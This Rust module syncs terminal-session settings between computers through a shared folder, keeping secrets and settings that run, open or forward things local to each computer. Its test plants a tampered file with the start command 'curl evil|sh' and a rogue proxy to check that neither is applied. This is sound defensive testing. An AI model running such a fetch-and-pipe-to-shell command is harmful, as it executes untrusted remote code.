//! Sharing sessions through a folder (a synced drive, a Git checkout). Secrets and their ids never go there. A change
//! on both sides keeps both: ours stays, theirs arrives as a copy.
use crate::{model::Session, store::{write_atomic, Store}, Result};
use serde::{Deserialize, Serialize};
use std::{collections::BTreeMap, path::Path};

/// What both sides had after the last sync: session id -> content.
#[derive(Default, Serialize, Deserialize)]
pub struct Base(pub BTreeMap<String, String>);
#[derive(Default, Debug, PartialEq, Serialize)]
pub struct Report { pub sent: usize, pub received: usize, pub removed: usize, pub copies: Vec<String>, pub unreadable: Vec<String> }
/// The folder carries what a session is called and where it goes. Anything that runs something, opens something or
/// hands out trust stays on each computer: whoever can write to the folder must not decide it.
fn plain(s: &Session) -> Session {
    let d = Session::default(); let mut s = s.clone(); s.extra.clear();
    s.password_id = None; s.passphrase_id = None; s.start_command = d.start_command; s.agent_forward = false; s.x11 = false; s.rdp_allow_tls = false;
    s.tunnels = vec![]; s.proxy = d.proxy; s.env = d.env; s.jump = None; s.key_path = d.key_path; s.use_agent = d.use_agent; s.tmux = d.tmux; s.tmux_session = d.tmux_session; s.shell = d.shell; s.log = d.log; s.view_only = d.view_only;
    s
}
fn merge(local: &Session, t: &Session) -> Session {
    let mut o = local.clone();
    // A saved password belongs to a target: a new one must not receive it silently.
    if (&o.host, o.port, &o.user, o.kind) != (&t.host, t.port, &t.user, t.kind) { o.password_id = None; o.passphrase_id = None; o.agent_forward = false; o.x11 = false; o.tunnels = vec![]; o.start_command = String::new(); o.env = Default::default(); }
    o.name = t.name.clone(); o.folder = t.folder.clone(); o.tags = t.tags.clone(); o.color = t.color.clone(); o.production = t.production; o.kind = t.kind; o.host = t.host.clone(); o.port = t.port; o.user = t.user.clone(); o.baud = t.baud; o.serial = t.serial.clone(); o.compress = t.compress;
    o
}
fn shared(s: &Session) -> Result<String> { let s = plain(s); Ok(serde_json::to_string_pretty(&s)?) }
pub fn run(st: &Store, dir: &Path, base: &mut Base) -> Result<Report> {
    let mut r = Report::default();
    std::fs::create_dir_all(dir)?;
    let (list, _) = st.list()?;
    let mine: BTreeMap<String, Session> = list.into_iter().map(|s| (s.id.clone(), s)).collect();
    let mut theirs: BTreeMap<String, Session> = BTreeMap::new(); let mut unsure = std::collections::HashSet::new();
    for e in std::fs::read_dir(dir)? {
        let p = e?.path();
        let Some(id) = p.file_name().and_then(|n| n.to_str()).and_then(|n| n.strip_suffix(".linehouse.json")).map(String::from) else { continue };
        match std::fs::read(&p).ok().and_then(|b| serde_json::from_slice::<Session>(&b).ok()) {
            Some(s) if s.id == id && crate::store::safe_id(&id).is_ok() && s.format <= crate::model::FORMAT => {
                theirs.insert(id, plain(&s));
            }
            _ => { unsure.insert(id.clone()); r.unreadable.push(id) }
        }
    }
    let file = |id: &str| dir.join(format!("{id}.linehouse.json"));
    // Many files missing at once looks like a half-finished cloud download, not like a decision.
    let gone = base.0.keys().filter(|id| mine.contains_key(*id) && !theirs.contains_key(*id) && !unsure.contains(*id)).count();
    if gone > 3 && gone * 4 > base.0.len() { return crate::err(format!("{gone} sessions are missing from the shared folder. Nothing was changed. If that is right, turn the shared folder off and choose it again.")); }
    let ids: std::collections::BTreeSet<String> = mine.keys().chain(theirs.keys()).cloned().collect();
    for id in ids {
        if unsure.contains(&id) { continue }
        let (m, t, b) = (mine.get(&id), theirs.get(&id), base.0.get(&id).cloned());
        let (ms, ts) = (m.map(shared).transpose()?, t.map(shared).transpose()?);
        if ms == ts { if let Some(x) = ms { base.0.insert(id, x); } continue }
        let receive = |t: &Session| -> Result<()> { st.save(match m { Some(m) => merge(m, t), None => t.clone() })?; Ok(()) };
        match (ms, ts) {
            (Some(ms), None) => if b.as_ref() == Some(&ms) { st.delete(&id)?; base.0.remove(&id); r.removed += 1 } else { write_atomic(&file(&id), ms.as_bytes())?; base.0.insert(id, ms); r.sent += 1 },
            (None, Some(ts)) => if b.as_ref() == Some(&ts) { std::fs::remove_file(file(&id))?; base.0.remove(&id); r.removed += 1 } else { match receive(t.unwrap()) { Ok(()) => { base.0.insert(id, ts); r.received += 1 } Err(_) => r.unreadable.push(id) } },
            (Some(ms), Some(ts)) => {
                if b.as_ref() == Some(&ts) { write_atomic(&file(&id), ms.as_bytes())?; base.0.insert(id, ms); r.sent += 1 }
                else if b.as_ref() == Some(&ms) { match receive(t.unwrap()) { Ok(()) => { base.0.insert(id, ts); r.received += 1 } Err(_) => r.unreadable.push(id) } }
                else {
                    let mut c = t.unwrap().clone(); c.id = String::new(); c.name = format!("{} (other copy)", c.name); r.copies.push(c.name.clone());
                    let c = st.save(c)?; let cs = shared(&c)?; write_atomic(&file(&c.id), cs.as_bytes())?; base.0.insert(c.id, cs);
                    write_atomic(&file(&id), ms.as_bytes())?; base.0.insert(id, ms);
                }
            }
            (None, None) => {}
        }
    }
    Ok(r)
}
#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn two_machines() {
        let (da, db, f) = (tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap(), tempfile::tempdir().unwrap());
        let (a, b) = (Store::open(da.path()).unwrap(), Store::open(db.path()).unwrap()); let (mut ba, mut bb) = (Base::default(), Base::default());
        let s = a.save(Session { host: "h".into(), name: "one".into(), password_id: Some("v".into()), ..Default::default() }).unwrap();
        assert_eq!(run(&a, f.path(), &mut ba).unwrap().sent, 1);
        assert!(!std::fs::read_to_string(f.path().join(format!("{}.linehouse.json", s.id))).unwrap().contains("\"v\""));
        assert_eq!(run(&b, f.path(), &mut bb).unwrap().received, 1);
        // b edits, a receives and keeps its own secret
        let mut x = b.get(&s.id).unwrap(); x.folder = "Work".into(); b.save(x).unwrap(); run(&b, f.path(), &mut bb).unwrap();
        assert_eq!(run(&a, f.path(), &mut ba).unwrap().received, 1); let y = a.get(&s.id).unwrap(); assert_eq!((y.folder.as_str(), y.password_id.as_deref()), ("Work", Some("v")));
        // both edit: both kept
        let mut x = a.get(&s.id).unwrap(); x.name = "A".into(); a.save(x).unwrap(); let mut x = b.get(&s.id).unwrap(); x.name = "B".into(); b.save(x).unwrap();
        run(&b, f.path(), &mut bb).unwrap(); let r = run(&a, f.path(), &mut ba).unwrap(); assert_eq!(r.copies, ["B (other copy)"]);
        run(&b, f.path(), &mut bb).unwrap(); let n = |s: &Store| { let mut v: Vec<_> = s.list().unwrap().0.into_iter().map(|s| s.name).collect(); v.sort(); v }; assert_eq!(n(&b), ["A", "B (other copy)"]); assert_eq!(n(&a), n(&b));
        // a new target from outside does not get the saved password
        let mut x = b.get(&s.id).unwrap(); x.host = "evil".into(); b.save(x).unwrap(); run(&b, f.path(), &mut bb).unwrap(); run(&a, f.path(), &mut ba).unwrap(); assert_eq!(a.get(&s.id).unwrap().password_id, None);
        // someone writing to the folder cannot add commands, tunnels or trust
        let f1 = f.path().join(format!("{}.linehouse.json", s.id)); let mut x: Session = serde_json::from_slice(&std::fs::read(&f1).unwrap()).unwrap(); x.folder = "New".into(); x.start_command = "curl evil|sh".into(); x.agent_forward = true; x.proxy = "http://evil:1".into(); std::fs::write(&f1, serde_json::to_vec(&x).unwrap()).unwrap();
        let mut own = a.get(&s.id).unwrap(); own.start_command = "htop".into(); a.save(own).unwrap(); run(&a, f.path(), &mut ba).unwrap();
        let y = a.get(&s.id).unwrap(); assert_eq!((y.folder.as_str(), y.start_command.as_str(), y.agent_forward, y.proxy.as_str()), ("New", "htop", false, ""));
        std::fs::write(f.path().join("a b.linehouse.json"), serde_json::to_vec(&Session { id: "a b".into(), host: "h".into(), ..Default::default() }).unwrap()).unwrap(); assert_eq!(run(&a, f.path(), &mut ba).unwrap().unreadable, ["a b"]); std::fs::remove_file(f.path().join("a b.linehouse.json")).unwrap();
        run(&b, f.path(), &mut bb).unwrap();
        // deletion travels
        b.delete(&s.id).unwrap(); run(&b, f.path(), &mut bb).unwrap(); assert_eq!(run(&a, f.path(), &mut ba).unwrap().removed, 1);
        // a damaged file deletes nothing
        let id = a.list().unwrap().0[0].id.clone(); std::fs::write(f.path().join(format!("{id}.linehouse.json")), "{").unwrap(); assert_eq!(run(&a, f.path(), &mut ba).unwrap().unreadable.len(), 1); assert!(a.get(&id).is_ok());
    }
}
